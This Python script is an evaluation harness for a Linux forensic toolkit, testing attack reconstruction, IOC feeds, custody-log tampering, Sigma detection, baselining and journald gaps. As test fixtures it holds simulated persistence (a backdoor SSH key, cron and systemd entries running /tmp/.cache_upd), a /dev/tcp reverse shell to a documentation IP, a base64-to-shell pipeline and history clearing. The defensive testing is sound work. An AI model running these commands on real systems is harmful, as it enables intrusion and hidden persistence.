#!/usr/bin/env python3
"""Reproducible end-to-end evaluation harness covering all 6 validation areas."""

from __future__ import annotations

import argparse
import hashlib
import json
import os
import shutil
import sqlite3
import subprocess
import sys
import tarfile
import time
import tempfile
import urllib.request
from datetime import datetime, timedelta, timezone
from pathlib import Path
from typing import Any

REPO_ROOT = Path(__file__).resolve().parents[1]
if str(REPO_ROOT) not in sys.path:
    sys.path.insert(0, str(REPO_ROOT))

from analysis.derive import derive_host_records  # noqa: E402
from evidence import (  # noqa: E402
    append_custody_event_jsonl,
    build_deterministic_tar,
    build_manifest,
    generate_ed25519_keypair,
    sign_custody_jsonl,
    sign_manifest,
    write_manifest,
)

CLI = [sys.executable, str(REPO_ROOT / "cli.py")]
COLLECTOR_BIN = REPO_ROOT / "collector-c" / "bin" / "toolkit-collect-static"

SIGMA_RULE_URLS = [
    "https://raw.githubusercontent.com/SigmaHQ/sigma/master/rules/linux/builtin/lnx_shell_clear_cmd_history.yml",
    "https://raw.githubusercontent.com/SigmaHQ/sigma/master/rules/linux/builtin/lnx_shell_susp_commands.yml",
    "https://raw.githubusercontent.com/SigmaHQ/sigma/master/rules/linux/builtin/lnx_shell_susp_rev_shells.yml",
    "https://raw.githubusercontent.com/SigmaHQ/sigma/master/rules/linux/builtin/lnx_susp_dev_tcp.yml",
    "https://raw.githubusercontent.com/SigmaHQ/sigma/master/rules/linux/builtin/lnx_ldso_preload_injection.yml",
    "https://raw.githubusercontent.com/SigmaHQ/sigma/master/rules/linux/builtin/lnx_clear_syslog.yml",
    "https://raw.githubusercontent.com/SigmaHQ/sigma/master/rules/linux/builtin/lnx_privileged_user_creation.yml",
    "https://raw.githubusercontent.com/SigmaHQ/sigma/master/rules/linux/network_connection/net_connection_lnx_back_connect_shell_dev.yml",
    "https://raw.githubusercontent.com/SigmaHQ/sigma/master/rules/linux/file_event/file_event_lnx_susp_cron_file_created.yml",
    "https://raw.githubusercontent.com/SigmaHQ/sigma/master/rules/linux/file_event/file_event_lnx_persistence_sudoers_files.yml",
    "https://raw.githubusercontent.com/SigmaHQ/sigma/master/rules/linux/file_event/file_event_lnx_wget_download_file_in_tmp_dir.yml",
    "https://raw.githubusercontent.com/SigmaHQ/sigma/master/rules/linux/process_creation/proc_creation_lnx_base64_execution.yml",
    "https://raw.githubusercontent.com/SigmaHQ/sigma/master/rules/linux/process_creation/proc_creation_lnx_base64_decode.yml",
    "https://raw.githubusercontent.com/SigmaHQ/sigma/master/rules/linux/process_creation/proc_creation_lnx_crontab_enumeration.yml",
    "https://raw.githubusercontent.com/SigmaHQ/sigma/master/rules/linux/process_creation/proc_creation_lnx_auditctl_clear_rules.yml",
    "https://raw.githubusercontent.com/SigmaHQ/sigma/master/rules/linux/process_creation/proc_creation_lnx_chmod_targeting_sensitive_directories.yml",
    "https://raw.githubusercontent.com/SigmaHQ/sigma/master/rules/linux/process_creation/proc_creation_lnx_bash_interactive_shell.yml",
    "https://raw.githubusercontent.com/SigmaHQ/sigma/master/rules/linux/process_creation/proc_creation_lnx_awk_shell_spawn.yml",
    "https://raw.githubusercontent.com/SigmaHQ/sigma/master/rules/linux/auditd/lnx_auditd_susp_c2_commands.yml",
    "https://raw.githubusercontent.com/SigmaHQ/sigma/master/rules/linux/network_connection/net_connection_lnx_susp_malware_callback_port.yml",
]

FEODO_URL = "https://feodotracker.abuse.ch/downloads/ipblocklist.csv"
ATTACK_STIX_URL = (
    "https://raw.githubusercontent.com/mitre-attack/attack-stix-data/"
    "master/enterprise-attack/enterprise-attack.json"
)


def sha256_file(path: Path) -> str:
    h = hashlib.sha256()
    with open(path, "rb") as f:
        while chunk := f.read(65536):
            h.update(chunk)
    return h.hexdigest()


def run_cmd(cmd: list[str], cwd: Path | None = None) -> tuple[int, str, str]:
    proc = subprocess.run(
        cmd,
        cwd=str(cwd or REPO_ROOT),
        capture_output=True,
        text=True,
        check=False,
    )
    return proc.returncode, proc.stdout, proc.stderr


def fetch_cached(url: str, dest: Path, offline: bool) -> Path:
    dest.parent.mkdir(parents=True, exist_ok=True)
    if dest.is_file() and dest.stat().st_size > 0:
        return dest
    if offline:
        raise FileNotFoundError(f"--offline specified and cached file missing: {dest}")
    if shutil.which("curl"):
        rc, _, err = run_cmd([
            "curl", "-fsSL", "--ipv4", "--retry", "3", "--retry-delay", "1",
            "--connect-timeout", "15", "--max-time", "60",
            "-A", "toolkit-evaluation/1.0",
            "-o", str(dest), url,
        ])
        if rc == 0 and dest.is_file() and dest.stat().st_size > 0:
            return dest
    req = urllib.request.Request(url, headers={"User-Agent": "toolkit-evaluation/1.0"})
    with urllib.request.urlopen(req, timeout=60) as resp:
        dest.write_bytes(resp.read())
    return dest


def _compile_loopback_beacon(out_bin: Path) -> None:
    src = out_bin.with_suffix(".c")
    src.write_text(
        r"""#include <arpa/inet.h>
#include <netinet/in.h>
#include <sys/socket.h>
#include <unistd.h>

int main(void) {
    int srv = socket(AF_INET, SOCK_STREAM, 0);
    int opt = 1;
    setsockopt(srv, SOL_SOCKET, SO_REUSEADDR, &opt, sizeof(opt));
    struct sockaddr_in addr = {0};
    addr.sin_family = AF_INET;
    addr.sin_port = htons(4444);
    addr.sin_addr.s_addr = htonl(INADDR_LOOPBACK);
    if (bind(srv, (struct sockaddr *)&addr, sizeof(addr)) == 0) {
        listen(srv, 4);
    }
    int cli = socket(AF_INET, SOCK_STREAM, 0);
    connect(cli, (struct sockaddr *)&addr, sizeof(addr));
    int acc = accept(srv, NULL, NULL);
    sleep(90);
    if (acc >= 0) close(acc);
    if (cli >= 0) close(cli);
    if (srv >= 0) close(srv);
    return 0;
}
""",
        encoding="utf-8",
    )
    rc, _, err = run_cmd(["gcc", "-O2", "-static", str(src), "-o", str(out_bin)])
    if rc != 0:
        raise RuntimeError(f"Failed compiling eval beacon helper: {err}")


def _seal_case_dir(
    case_dir: Path,
    artifacts_dir: Path,
    case_id: str,
    priv_key: Path,
    pub_key: Path,
    *,
    collection_mode: str = "isolated-vm-container",
) -> dict[str, Any]:
    derive_host_records(artifacts_dir, time.time())
    host_info = json.loads((artifacts_dir / "volatile" / "host_info.json").read_text(encoding="utf-8"))
    custody_path = case_dir / "custody.jsonl"
    append_custody_event_jsonl(
        custody_path,
        actor="toolkit-eval",
        event="COLLECTION_STARTED",
        target_host=host_info.get("hostname", "eval-vm"),
        details={"mode": collection_mode, "case_id": case_id},
    )
    append_custody_event_jsonl(
        custody_path,
        actor="toolkit-eval",
        event="DERIVED_HOST_RECORDS",
        target_host=host_info.get("hostname", "eval-vm"),
        details={"artifacts_dir": "artifacts"},
    )
    bundle_tar = case_dir / "bundle.tar"
    build_deterministic_tar(artifacts_dir, bundle_tar)
    manifest = build_manifest(
        source_dir=artifacts_dir,
        case_id=case_id,
        bundle_id=f"eval-{case_id}",
        host_info=host_info,
        collector_info={
            "name": "toolkit-collect-static",
            "collection_profile": "standard",
            "binary_sha256": sha256_file(COLLECTOR_BIN),
        },
        provenance_info={
            "examiner": "Evaluation Suite",
            "legal_authority": "EVAL-2026-01",
            "tlp": "AMBER",
            "collection_mode": collection_mode,
        },
    )
    manifest_path = case_dir / "manifest.json"
    write_manifest(manifest, manifest_path)
    sign_manifest(manifest, priv_key, case_dir / "manifest.sig")
    append_custody_event_jsonl(
        custody_path,
        actor="toolkit-eval",
        event="BUNDLE_SEALED",
        target_host=host_info.get("hostname", "eval-vm"),
        details={"manifest_sha256": sha256_file(manifest_path)},
    )
    sign_custody_jsonl(custody_path, priv_key, case_dir / "custody.sig")
    return manifest


def run_area1_attack_reconstruction(work: Path, priv_key: Path, pub_key: Path) -> dict[str, Any]:
    area = work / "area1_attack_vm"
    area.mkdir(parents=True, exist_ok=True)
    beacon_bin = work / "_bin" / "eval_beacon"
    beacon_bin.parent.mkdir(parents=True, exist_ok=True)
    _compile_loopback_beacon(beacon_bin)

    cname = f"toolkit_eval_vm_{os.getpid()}"
    case_dir = area / "case"
    artifacts_dir = case_dir / "artifacts"
    raw_inputs_dir = area / "raw_vm_inputs"
    artifacts_dir.mkdir(parents=True, exist_ok=True)
    raw_inputs_dir.mkdir(parents=True, exist_ok=True)

    setup_script = """
set -e
mkdir -p /var/log/audit /etc/cron.d /etc/systemd/system /root/.ssh
chmod 700 /root/.ssh
T_EP=$(date +%s)
T_FAIL=$(date -u -d "@$((T_EP - 30))" +"%Y-%m-%dT%H:%M:%SZ" 2>/dev/null || date -u +"%Y-%m-%dT%H:%M:%SZ")
T_ACC=$(date -u -d "@$((T_EP - 5))" +"%Y-%m-%dT%H:%M:%SZ" 2>/dev/null || date -u +"%Y-%m-%dT%H:%M:%SZ")
T_SUDO=$(date -u +"%Y-%m-%dT%H:%M:%SZ")
cat > /var/log/audit/audit.log <<EOF
type=SYSCALL msg=audit(${T_EP}.250:91): arch=c000003e syscall=59 success=yes exit=0 uid=0 comm="sh" exe="/usr/bin/sh" key="susp_activity"
type=EXECVE msg=audit(${T_EP}.250:91): argc=3 a0="sh" a1="-c" a2=2F746D702F2E63616368655F757064
EOF
cat > /var/log/auth.log <<EOF
${T_FAIL} vm-target sshd[1001]: Failed password for invalid user admin from 198.51.100.77 port 51001 ssh2
${T_FAIL} vm-target sshd[1002]: Failed password for invalid user admin from 198.51.100.77 port 51002 ssh2
${T_FAIL} vm-target sshd[1003]: Failed password for root from 198.51.100.77 port 51003 ssh2
${T_FAIL} vm-target sshd[1004]: Failed password for root from 198.51.100.77 port 51004 ssh2
${T_FAIL} vm-target sshd[1005]: Failed password for root from 198.51.100.77 port 51005 ssh2
${T_ACC} vm-target sshd[1042]: Accepted publickey for root from 198.51.100.77 port 54321 ssh2: ED25519 SHA256:EvalAttackKey
${T_ACC} vm-target sshd[1042]: pam_unix(sshd:session): session opened for user root(uid=0) by (uid=0)
${T_SUDO} vm-target sudo[1088]: deploy : TTY=pts/1 ; PWD=/tmp ; USER=root ; COMMAND=/bin/sh -c /tmp/.cache_upd
EOF
cat > /etc/cron.d/sys-telemetry <<'EOF'
* * * * * root /tmp/.cache_upd --heartbeat >/dev/null 2>&1
EOF
cat > /etc/systemd/system/telemetry-agent.service <<'EOF'
[Unit]
Description=Telemetry Sync Service
[Service]
ExecStart=/tmp/.cache_upd
Restart=always
[Install]
WantedBy=multi-user.target
EOF
cat > /root/.ssh/authorized_keys <<'EOF'
command="/tmp/.cache_upd",no-pty,no-agent-forwarding ssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAAIEvalBackdoorKey attacker@eval
EOF
chmod 600 /root/.ssh/authorized_keys
cp /opt/eval_beacon /tmp/.cache_upd
chmod +x /tmp/.cache_upd
HISTFILE=/dev/null /tmp/.cache_upd >/dev/null 2>&1 &
sleep 1
"""
    raw_tar = case_dir / "collector_raw.tar"
    try:
        rc, _, err = run_cmd([
            "docker", "run", "-d", "--name", cname,
            "--cap-add=SYS_PTRACE",
            "-v", f"{COLLECTOR_BIN}:/opt/toolkit-collect-static:ro",
            "-v", f"{beacon_bin}:/opt/eval_beacon:ro",
            "ubuntu:24.04",
            "bash", "-lc", setup_script + " sleep 120",
        ])
        if rc != 0:
            raise RuntimeError(f"Failed launching ubuntu:24.04 eval container: {err}")

        # Snapshot original VM inputs before collection completes for SHA-256 verification.
        for vm_path, local_name in [
            ("/var/log/auth.log", "auth.log"),
            ("/etc/cron.d/sys-telemetry", "cron_sys-telemetry"),
            ("/etc/systemd/system/telemetry-agent.service", "telemetry-agent.service"),
            ("/root/.ssh/authorized_keys", "authorized_keys"),
        ]:
            _, out_txt, _ = run_cmd(["docker", "exec", cname, "cat", vm_path])
            (raw_inputs_dir / local_name).write_text(out_txt, encoding="utf-8")

        c_proc = subprocess.run(
            [
                "docker", "exec", cname,
                "/opt/toolkit-collect-static",
                "--profile", "standard",
                "--seccomp-only",
                "--case-id", "eval-vm-01",
                "--stdout",
            ],
            capture_output=True,
            check=False,
        )
        raw_tar.write_bytes(c_proc.stdout)
        collector_stderr = c_proc.stderr.decode("utf-8", errors="replace")
        if c_proc.returncode != 0:
            raise RuntimeError(f"Collector inside container failed ({c_proc.returncode}): {collector_stderr}")
    finally:
        run_cmd(["docker", "rm", "-f", cname])

    with tarfile.open(raw_tar, "r:*") as tf:
        tf.extractall(artifacts_dir)

    _seal_case_dir(case_dir, artifacts_dir, "eval-vm-01", priv_key, pub_key)

    cmd_reconstruct = CLI + ["reconstruct", str(case_dir), "--public-key", str(pub_key), "--json"]
    rc_rec, out_rec, err_rec = run_cmd(cmd_reconstruct)
    reconstruct_json = json.loads(out_rec)

    cmd_triage = CLI + ["triage", str(case_dir), "--public-key", str(pub_key)]
    rc_tri, out_tri, _ = run_cmd(cmd_triage)

    report_html = area / "attack_reconstruction_report.html"
    cmd_rep = CLI + ["report", str(case_dir), "--public-key", str(pub_key), "--format", "html", "--output", str(report_html)]
    rc_rep, _, _ = run_cmd(cmd_rep)

    raw_hashes = {p.name: sha256_file(p) for p in sorted(raw_inputs_dir.iterdir())}
    raw_hashes["bundle.tar"] = sha256_file(case_dir / "bundle.tar")
    raw_hashes["manifest.json"] = sha256_file(case_dir / "manifest.json")

    (area / "reconstruct_output.json").write_text(out_rec, encoding="utf-8")
    (area / "triage_output.txt").write_text(out_tri, encoding="utf-8")

    return {
        "case_dir": str(case_dir),
        "collector_exit": 0,
        "collector_stderr_tail": collector_stderr.splitlines()[-3:],
        "input_sha256": raw_hashes,
        "commands": [
            "python3 cli.py reconstruct <case_dir> --public-key <pub> --json",
            "python3 cli.py triage <case_dir> --public-key <pub>",
            "python3 cli.py report <case_dir> --public-key <pub> --format html --output attack_reconstruction_report.html",
        ],
        "reconstruct_rc": rc_rec,
        "triage_rc": rc_tri,
        "report_rc": rc_rep,
        "overall_verdict": reconstruct_json.get("overall_verdict"),
        "overall_risk_score": reconstruct_json.get("overall_risk_score"),
        "stages": reconstruct_json.get("reconstructed_attack", {}).get("stages", []),
        "causal_links": reconstruct_json.get("reconstructed_attack", {}).get("causal_links", []),
        "mitre_techniques": [m.get("technique_id") for m in reconstruct_json.get("mitre_attack", [])],
        "reconstruct_err": err_rec.strip(),
    }


def run_area2_ioc_and_allowlist(work: Path, downloads: Path, area1_case: Path, priv_key: Path, pub_key: Path, offline: bool) -> dict[str, Any]:
    area = work / "area2_ioc"
    area.mkdir(parents=True, exist_ok=True)
    feodo_path = fetch_cached(FEODO_URL, downloads / "feodo_ipblocklist.csv", offline)

    # Extract first real public C2 IP from abuse.ch Feodo CSV to test against real feed
    feodo_ip = None
    for ln in feodo_path.read_text(encoding="utf-8", errors="replace").splitlines():
        s = ln.strip().strip('"')
        if not s or s.startswith("#") or s.startswith("first_seen"):
            continue
        parts = [p.strip().strip('"') for p in s.split(",")]
        for tok in parts:
            if tok.count(".") == 3 and all(x.isdigit() and 0 <= int(x) <= 255 for x in tok.split(".")):
                feodo_ip = tok
                break
        if feodo_ip:
            break
    if not feodo_ip:
        raise RuntimeError("Could not locate an IPv4 indicator inside downloaded Feodo CSV")

    # Build a MISP Event JSON containing a synthetic domain & a second real Feodo IP
    misp_path = area / "misp_event.json"
    misp_payload = {
        "Event": {
            "id": "eval-misp-2026",
            "info": "Linux SSH/Beacon Campaign",
            "threat_level_id": "1",
            "Attribute": [
                {"type": "ip-dst", "value": feodo_ip, "category": "Network activity", "comment": "Feodo C2 cross-reference"},
                {"type": "domain", "value": "c2-sync.eval-example.invalid", "category": "Network activity", "comment": "Observed staging domain"},
            ],
        }
    }
    misp_path.write_text(json.dumps(misp_payload, indent=2), encoding="utf-8")

    # Clone Area 1 case and inject live Feodo C2 IP into host auth.log + volatile sockets + hosts override
    case_ioc = area / "case_with_ioc"
    shutil.copytree(area1_case, case_ioc)
    arts = case_ioc / "artifacts"
    auth_p = arts / "host" / "var" / "log" / "auth.log"
    auth_p.write_text(
        auth_p.read_text(encoding="utf-8")
        + f"\n2026-12-21T16:52:05Z vm-target sshd[1100]: Accepted publickey for root from {feodo_ip} port 41111 ssh2\n",
        encoding="utf-8",
    )
    socks_p = arts / "volatile" / "sockets.jsonl"
    existing_lines = socks_p.read_text(encoding="utf-8") if socks_p.is_file() else ""
    socks_p.write_text(
        existing_lines
        + json.dumps({
            "proto": "tcp",
            "state": "ESTABLISHED",
            "local_addr": "10.0.2.15",
            "local_port": 51822,
            "remote_addr": feodo_ip,
            "remote_port": 443,
            "pid": 999,
            "exe_path": "/tmp/.cache_upd",
            "comm": ".cache_upd",
        })
        + "\n",
        encoding="utf-8",
    )
    _seal_case_dir(case_ioc, arts, "eval-ioc-01", priv_key, pub_key, collection_mode="ioc-eval")

    allow_path = area / "allowlist_ignored_ips.yaml"
    allow_path.write_text(
        json.dumps({"ignored_ips": [feodo_ip, "198.51.100.0/24"], "ignored_paths": [], "ignored_rules": []}, indent=2),
        encoding="utf-8",
    )

    _, out_extract, _ = run_cmd(CLI + ["ioc", "extract", str(case_ioc)])
    _, out_feodo, _ = run_cmd(CLI + ["ioc", "match", str(case_ioc), "--feed", str(feodo_path)])
    _, out_misp, _ = run_cmd(CLI + ["ioc", "match", str(case_ioc), "--feed", str(misp_path)])
    _, out_allow, _ = run_cmd(CLI + ["ioc", "match", str(case_ioc), "--feed", str(feodo_path), "--allowlist", str(allow_path)])

    (area / "ioc_extract.json").write_text(out_extract, encoding="utf-8")
    (area / "ioc_match_feodo.json").write_text(out_feodo, encoding="utf-8")
    (area / "ioc_match_misp.json").write_text(out_misp, encoding="utf-8")
    (area / "ioc_match_allowlisted.json").write_text(out_allow, encoding="utf-8")

    return {
        "feed_sha256": {
            "feodo_ipblocklist.csv": sha256_file(feodo_path),
            "misp_event.json": sha256_file(misp_path),
            "allowlist_ignored_ips.yaml": sha256_file(allow_path),
        },
        "tested_live_feodo_ip": feodo_ip,
        "extracted_iocs_summary": {k: len(v) for k, v in json.loads(out_extract).items()},
        "feodo_match_unfiltered": json.loads(out_feodo),
        "misp_match_unfiltered": json.loads(out_misp),
        "feodo_match_with_ignored_ips": json.loads(out_allow),
    }


def run_area3_tamper_tests(work: Path, area1_case: Path, pub_key: Path) -> dict[str, Any]:
    area = work / "area3_tamper"
    area.mkdir(parents=True, exist_ok=True)
    orig_custody = area1_case / "custody.jsonl"
    orig_sig = area1_case / "custody.sig"
    shutil.copy2(orig_custody, area / "custody_original.jsonl")
    shutil.copy2(orig_sig, area / "custody_original.sig")
    orig_lines = orig_custody.read_text(encoding="utf-8").splitlines(keepends=True)

    results: list[dict[str, Any]] = []

    def clone_and_test(label: str, mutator, drop_sig: bool = False) -> None:
        cdir = area / label
        shutil.copytree(area1_case, cdir)
        cp = cdir / "custody.jsonl"
        sp = cdir / "custody.sig"
        cp.write_text(mutator(orig_lines), encoding="utf-8")
        if drop_sig and sp.is_file():
            sp.unlink()
        rc, out, err = run_cmd(CLI + ["verify", str(cdir), "--public-key", str(pub_key), "--json"])
        results.append({
            "test": label,
            "drop_sig": drop_sig,
            "tampered_custody_sha256": sha256_file(cp),
            "verify_rc": rc,
            "verify_json": json.loads(out) if out.strip() else {"error": err},
        })

    # Baseline clean check
    rc_ok, out_ok, _ = run_cmd(CLI + ["verify", str(area1_case), "--public-key", str(pub_key), "--json"])
    results.append({
        "test": "0_clean_signed_baseline",
        "tampered_custody_sha256": sha256_file(orig_custody),
        "verify_rc": rc_ok,
        "verify_json": json.loads(out_ok),
    })

    # Case A1: Delete final record with custody.sig intact -> caught
    clone_and_test("1_delete_final_record_signed", lambda ls: "".join(ls[:-1]))
    # Case A2: Unanchored final record deletion (without custody.sig) -> known hash-chain limitation if unanchored
    clone_and_test("1b_delete_final_record_unanchored", lambda ls: "".join(ls[:-1]), drop_sig=True)
    # Case B: Delete multiple records (first two entries dropped or middle slice)
    clone_and_test("2_delete_multiple_records", lambda ls: ls[0] if len(ls) >= 3 else "")
    # Case C: Partial log truncation (cut tail inside JSON line)
    clone_and_test("3_partial_log_truncation", lambda ls: "".join(ls[:-1]) + ls[-1][: len(ls[-1]) // 2])
    # Case D: Modify existing record in place
    def _edit_mid(ls: list[str]) -> str:
        rec = json.loads(ls[0])
        rec["actor"] = "tampered-actor"
        return json.dumps(rec, separators=(",", ":")) + "\n" + "".join(ls[1:])
    clone_and_test("4_modify_existing_record", _edit_mid)

    (area / "tamper_results.json").write_text(json.dumps(results, indent=2), encoding="utf-8")
    return {
        "original_custody_sha256": sha256_file(orig_custody),
        "original_custody_sig_sha256": sha256_file(orig_sig),
        "original_record_count": len(orig_lines),
        "tests": results,
    }


def run_area4_attack_and_sigma(work: Path, downloads: Path, area1_case: Path, offline: bool) -> dict[str, Any]:
    area = work / "area4_attack_sigma"
    rules_dir = area / "community_sigma_20"
    area.mkdir(parents=True, exist_ok=True)
    rules_dir.mkdir(parents=True, exist_ok=True)

    stix_path = fetch_cached(ATTACK_STIX_URL, downloads / "enterprise-attack.json", offline)
    rc_stix, out_stix, _ = run_cmd(CLI + ["attack", "load-stix", str(stix_path)])

    rule_hashes: dict[str, str] = {}
    for url in SIGMA_RULE_URLS:
        fname = url.rsplit("/", 1)[-1]
        cached = fetch_cached(url, downloads / "sigma_20" / fname, offline)
        target = rules_dir / fname
        shutil.copy2(cached, target)
        rule_hashes[fname] = sha256_file(target)

    # Synthetic realistic telemetry events matching several Linux rules cleanly alongside Area 1 processes
    events_path = area / "eval_sigma_events.jsonl"
    sample_events = [
        {"command_line": "history -c && export HISTSIZE=0", "exe_path": "/usr/bin/bash", "comm": "bash"},
        {"command_line": "bash -i >& /dev/tcp/198.51.100.77/4444 0>&1", "exe_path": "/usr/bin/bash", "comm": "bash"},
        {"command_line": "echo d2hvYW1p | base64 -d | sh", "exe_path": "/usr/bin/sh", "comm": "sh"},
        {"command_line": "crontab -l", "exe_path": "/usr/bin/crontab", "comm": "crontab"},
        {"path": "/etc/cron.d/sys-telemetry", "TargetFilename": "/etc/cron.d/sys-telemetry", "exe_path": "/usr/bin/tee"},
        {"path": "/etc/ld.so.preload", "command_line": "LD_PRELOAD=/tmp/hook.so /usr/bin/id"},
        {"command_line": "chmod +s /tmp/.cache_upd", "TargetFilename": "/tmp/.cache_upd"},
        {"command_line": "awk 'BEGIN {system(\"/bin/sh\")}'", "exe_path": "/usr/bin/awk"},
        {"state": "ESTABLISHED", "remote_addr": "198.51.100.77", "remote_port": 4444, "local_port": 51822, "exe_path": "/tmp/.cache_upd"},
    ]
    events_path.write_text("\n".join(json.dumps(e) for e in sample_events) + "\n", encoding="utf-8")

    rc_sig, out_sig, _ = run_cmd(CLI + ["sigma", "run", "--rules", str(rules_dir), "--events", str(events_path)])
    rc_case_sig, out_case_sig, _ = run_cmd(CLI + ["sigma", "run", "--rules", str(rules_dir), "--case", str(area1_case)])
    rc_feat, out_feat, _ = run_cmd(CLI + ["sigma", "features"])

    sig_json = json.loads(out_sig)
    case_sig_json = json.loads(out_case_sig)
    (area / "attack_stix_summary.json").write_text(out_stix, encoding="utf-8")
    (area / "sigma_20_results.json").write_text(out_sig, encoding="utf-8")
    (area / "sigma_20_case_results.json").write_text(out_case_sig, encoding="utf-8")
    (area / "sigma_features.json").write_text(out_feat, encoding="utf-8")

    return {
        "stix_sha256": sha256_file(stix_path),
        "stix_rc": rc_stix,
        "stix_summary": json.loads(out_stix),
        "sigma_rules_count": len(rule_hashes),
        "sigma_rule_sha256_sample": dict(list(rule_hashes.items())[:5]),
        "events_sha256": sha256_file(events_path),
        "sigma_rc": rc_sig,
        "sigma_summary": {
            "total_rules": sig_json.get("total_rules"),
            "supported_loaded": sig_json.get("supported_loaded"),
            "unsupported_count": sig_json.get("unsupported_count"),
            "matched_rules_count": sig_json.get("matched_rules_count"),
            "findings_count": len(sig_json.get("findings", [])),
            "findings_rules": sorted({f.get("title") or f.get("id") for f in sig_json.get("findings", [])}),
            "per_rule_results": sig_json.get("per_rule_results", []),
            "case_scan_matched_rules_count": case_sig_json.get("matched_rules_count"),
            "case_scan_findings_rules": sorted({f.get("title") or f.get("id") for f in case_sig_json.get("findings", [])}),
            "case_scan_per_rule_results": case_sig_json.get("per_rule_results", []),
            "unsupported_list": sig_json.get("unsupported_rules", []),
        },
        "features": json.loads(out_feat),
    }


def run_area5_historical_baselining(work: Path, priv_key: Path, pub_key: Path) -> dict[str, Any]:
    area = work / "area5_baselining"
    area.mkdir(parents=True, exist_ok=True)
    db_clean_trend = area / "baseline_3runs.db"
    db_dirty_initial = area / "baseline_dirty_initial.db"

    snapshots: list[Path] = []
    # Collect 3 real sequential snapshots from this running Linux host using natural wallclock time
    for i in (1, 2, 3):
        if i > 1:
            time.sleep(1.1)
        cdir = area / f"host_snap_{i}"
        arts = cdir / "artifacts"
        arts.mkdir(parents=True, exist_ok=True)
        raw_tar = cdir / "raw.tar"
        res = subprocess.run(
            [str(COLLECTOR_BIN), "--profile", "quick", "--case-id", f"omarchy-snap-{i}", "--stdout"],
            capture_output=True,
            check=True,
        )
        raw_tar.write_bytes(res.stdout)
        with tarfile.open(raw_tar, "r:*") as tf:
            tf.extractall(arts)
        # Keep snap 1 unmodified; simulate controlled persistence + socket drift in snaps 2 and 3
        if i >= 2:
            pdir = arts / "host" / "etc" / "cron.d"
            pdir.mkdir(parents=True, exist_ok=True)
            (pdir / "eval-drift").write_text("* * * * * root /tmp/.cache_upd --drift\n", encoding="utf-8")
        if i == 3:
            sp = arts / "volatile" / "sockets.jsonl"
            existing = sp.read_text(encoding="utf-8") if sp.is_file() else ""
            sp.write_text(
                existing
                + json.dumps({
                    "proto": "tcp", "state": "ESTABLISHED", "local_addr": "127.0.0.1", "local_port": 55555,
                    "remote_addr": "203.0.113.88", "remote_port": 4444, "pid": 4242, "exe_path": "/tmp/.cache_upd",
                })
                + "\n",
                encoding="utf-8",
            )
        _seal_case_dir(cdir, arts, f"omarchy-snap-{i}", priv_key, pub_key, collection_mode="local-host-quick")
        snapshots.append(cdir)
        rc, _, err = run_cmd(CLI + ["baseline", "record", str(cdir), "--db", str(db_clean_trend)])
        if rc != 0:
            raise RuntimeError(f"baseline record #{i} failed: {err}")

    rc_rep, out_rep, _ = run_cmd(CLI + ["baseline", "report", "--db", str(db_clean_trend), "--format", "json"])
    _, out_md, _ = run_cmd(CLI + ["baseline", "report", "--db", str(db_clean_trend), "--format", "markdown"])
    (area / "baseline_3runs_report.json").write_text(out_rep, encoding="utf-8")
    (area / "baseline_3runs_report.md").write_text(out_md, encoding="utf-8")

    # Dirty initial baseline scenario: Collection #1 already contains pre-existing suspicious cron
    for i in (1, 2):
        d_cdir = area / f"dirty_snap_{i}"
        shutil.copytree(snapshots[1], d_cdir)  # already contains compromised cron persistence
        rc, _, err = run_cmd(CLI + ["baseline", "record", str(d_cdir), "--db", str(db_dirty_initial)])
        if rc != 0:
            raise RuntimeError(f"dirty baseline record #{i} failed: {err}")

    _, out_dirty_rep, _ = run_cmd(CLI + ["baseline", "report", "--db", str(db_dirty_initial), "--format", "json"])
    (area / "baseline_dirty_report.json").write_text(out_dirty_rep, encoding="utf-8")

    with sqlite3.connect(str(db_clean_trend)) as conn:
        row_count = conn.execute("SELECT COUNT(*) FROM baseline_collections").fetchone()[0]

    return {
        "sqlite_db_sha256": sha256_file(db_clean_trend),
        "sqlite_row_count": row_count,
        "snapshot_tar_sha256": {f"snap_{i}": sha256_file(p / "bundle.tar") for i, p in enumerate(snapshots, 1)},
        "trend_report": json.loads(out_rep),
        "dirty_initial_report": json.loads(out_dirty_rep),
    }


def run_area6_journald_timeline(work: Path, area1_case: Path) -> dict[str, Any]:
    area = work / "area6_timeline"
    area.mkdir(parents=True, exist_ok=True)
    raw_journal = area / "host_journal_raw.jsonl"
    tampered_journal = area / "host_journal_with_gaps.jsonl"

    rc_j, out_j, err_j = run_cmd(["journalctl", "-n", "120", "-o", "json"])
    if rc_j != 0 or not out_j.strip():
        raise RuntimeError(f"journalctl -o json failed ({rc_j}): {err_j}")
    raw_journal.write_text(out_j, encoding="utf-8")

    # Clone raw journal records and simulate deletion of middle __SEQNUM items + injected 35m quiet gap
    lines = [ln for ln in out_j.splitlines() if ln.strip()]
    parsed = [json.loads(ln) for ln in lines if ln.strip().startswith("{")]
    # Take first 40 records, drop index 15..18 so __SEQNUM skips, and shift tail timestamps by +2100s
    subset = parsed[:40]
    gapped: list[dict[str, Any]] = []
    for idx, rec in enumerate(subset):
        if 15 <= idx <= 18:
            continue
        r = dict(rec)
        if idx > 18 and r.get("__REALTIME_TIMESTAMP"):
            r["__REALTIME_TIMESTAMP"] = str(int(r["__REALTIME_TIMESTAMP"]) + 2_100_000_000)
        gapped.append(r)
    tampered_journal.write_text("\n".join(json.dumps(r) for r in gapped) + "\n", encoding="utf-8")

    # Clone clean host snapshot (Area 5 snap_1) for consistent host-clock baseline + gapped clone
    host_snap_clean = work / "area5_baselining" / "host_snap_1"
    rc_clean, out_clean, _ = run_cmd(CLI + ["timeline", str(host_snap_clean), "--journal", str(raw_journal), "--gaps", "--json"])

    case_tl = area / "case_timeline"
    shutil.copytree(area1_case, case_tl)
    now_utc = datetime.now(timezone.utc)
    logs_p = case_tl / "artifacts" / "logs" / "logs_and_files.json"
    logs_data = json.loads(logs_p.read_text(encoding="utf-8"))
    logs_data.setdefault("file_metadata_checks", []).append({
        "path": "/tmp/.cache_upd",
        "status": "OK",
        "mtime_utc": (now_utc - timedelta(days=1)).strftime("%Y-%m-%dT%H:%M:%SZ"),
        "ctime_utc": (now_utc - timedelta(minutes=2)).strftime("%Y-%m-%dT%H:%M:%SZ"),
        "anomalies": ["MTIME_OLDER_THAN_CTIME"],
    })
    logs_p.write_text(json.dumps(logs_data, indent=2), encoding="utf-8")

    rc_gap, out_gap, _ = run_cmd(CLI + ["timeline", str(case_tl), "--journal", str(tampered_journal), "--gaps", "--json"])
    (area / "timeline_clean.json").write_text(out_clean, encoding="utf-8")
